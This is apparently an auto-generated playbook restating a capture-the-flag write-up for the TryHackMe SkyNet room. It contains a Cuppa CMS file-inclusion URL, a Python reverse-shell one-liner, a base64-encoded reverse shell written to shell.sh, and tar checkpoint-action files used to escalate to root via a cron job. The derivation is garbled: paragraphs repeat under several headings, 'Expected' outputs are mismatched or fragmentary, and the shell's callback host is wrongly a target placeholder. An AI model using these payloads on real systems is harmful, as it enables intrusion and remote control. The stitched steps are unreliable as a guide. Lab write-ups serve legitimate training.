# SkyNet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9094B112D876731`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/skynet.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/skynet.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap revealed: So, a website, a mail server and samba shares. dirb on the website revealed a mail application, SquirrelMail, under /squirrelmail. The login page looked simple enough, but I needed a username and password. enum4linux on the smb share revealed a username milesdyson and two shares: /anonymous and a restricted /milesdyson

## Concept

nmap revealed: So, a website, a mail server and samba shares. dirb on the website revealed a mail application, SquirrelMail, under /squirrelmail. The login page looked simple enough, but I needed a username and password. enum4linux on the smb share revealed a username milesdyson and two shares: /anonymous and a restricted /milesdyson

## Objective

Reproduce the documented solution for SkyNet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- Mail server, authed smb and hidden CMS
- Remote file inclusion and shell
- cronjobs and admin

## Tools

nmap, dirb, burpsuite, netcat, python, file, hydra, smbclient

## Phases

### recon: Recon

nmap revealed: So, a website, a mail server and samba shares. dirb on the website revealed a mail application, SquirrelMail, under /squirrelmail. The login page looked simple enough, but I needed a username and password. enum4linux on the smb share revealed a username milesdyson and two shares: /anonymous and a restricted /milesdyson

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-29 03:49 UTC
Nmap scan report for ip-10-10-20-144.eu-west-1.compute.internal ({target_ip})
Host is up (0.00057s latency).
Not shown: 65529 closed ports
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
110/tcp open  pop3
139/tcp open  netbios-ssn
143/tcp open  imap
445/tcp open  microsoft-ds
MAC Address: 02:33:4B:B9:0C:CE (Unknown)

Nmap done: 1 IP address (1 host up) scanned in 2.88 seconds

### analysis: Mail server, authed smb and hidden CMS

After logging in to squirrelmail, I found an email that contained a new SMB password: I promptly used this with smbclient -U milesdyson to access the restricted share. In there, a level or two deep and buried in a huge set of markdown files I found a text file called important.txt Inside this was a list of tasks: I browsed to that path and found a hidden page on the main site. A dirb on the page revealed /45kra24zxs28v3yd/administrator, which when browsed to, revealed itself as 'Cuppa CMS'.

Documented artifact:
Subject:   	Samba Password reset
From:   	skynet@skynet
Date:   	Tue, September 17, 2019 10:10 pm
Priority:   	Normal
Options:   	View Full Header |  View Printable Version  | Download this as a file

We have changed your smb password after system malfunction.
Password: <REDACTED_SECRET>`

**Expected:** 1. Add features to beta CMS /45kra24zxs28v3yd
2. Work on T-800 Model 101 blueprints
3. Spend more time with my wife

### exploitation: Remote file inclusion and shell

Cuppa is vulnerable to remote file inclusion, even unauthenticated, as described here on exploit-db: https://www.exploit-db.com/exploits/25971 I tested this with /45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/passwd and successfully got the contents of the local passwd file, all to the good. Next I quickly grabbed the user flag, guessing it would be as it is on most TryHackMe VMs: /home/milesdyson/user.txt. Success! The exploit would include

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Expected:** showed up.

**Fallback:** when I find nc -e doesn't work: To get it working with the exploit, I url-encoded the above using Burp, then I stuck it into the url cmd parameter while I had a netcat listener running.

### analysis: cronjobs and admin

First I fixed up the shell with the standard python tty: python -c "import pty; pty.spawn('/bin/bash')". Then I tried sudo -l but it required the www-data password. Next step was to browse about and see what I could see. In /home/milesdyson there were a few funny things, including .bash_history symlinked to /dev/null (a way of obliterating any tracks? Must remember that...). More interesting was a folder owned by root called 'backups'. In there were two files: a backup.tgz file, and a backup.sh.

Documented artifact:
touch ./--checkpoint=1
touch ./--checkpoint-action=exec=sh\ shell.sh

**Expected:** #!/bin/bash
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz *

### analysis: cronjobs and admin (command 2)

First I fixed up the shell with the standard python tty: python -c "import pty; pty.spawn('/bin/bash')". Then I tried sudo -l but it required the www-data password. Next step was to browse about and see what I could see. In /home/milesdyson there were a few funny things, including .bash_history symlinked to /dev/null (a way of obliterating any tracks? Must remember that...). More interesting was a folder owned by root called 'backups'. In there were two files: a backup.tgz file, and a backup.sh.

```bash
echo cHl0aG9uIC1jICdpbXBvcnQgc29ja2V0LHN1YnByb2Nlc3Msb3M7cz1zb2NrZXQuc29ja2V0KHNvY2tldC5BRl9JTkVULHNvY2tldC5TT0NLX1NUUkVBTSk7cy5jb25uZWN0KCgiMTAuMTAuMTUxLjQ3Iiw0NDQ0KSk7b3MuZHVwMihzLmZpbGVubygpLDApOyBvcy5kdXAyKHMuZmlsZW5vKCksMSk7IG9zLmR1cDIocy5maWxlbm8oKSwyKTtwPXN1YnByb2Nlc3MuY2FsbChbIi9iaW4vc2giLCItaSJdKTsn | base64 -d > shell.sh
```

**Expected:** #!/bin/bash
cd /var/www/html
tar cf /home/milesdyson/backups/backup.tgz *

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/skynet.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/skynet.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
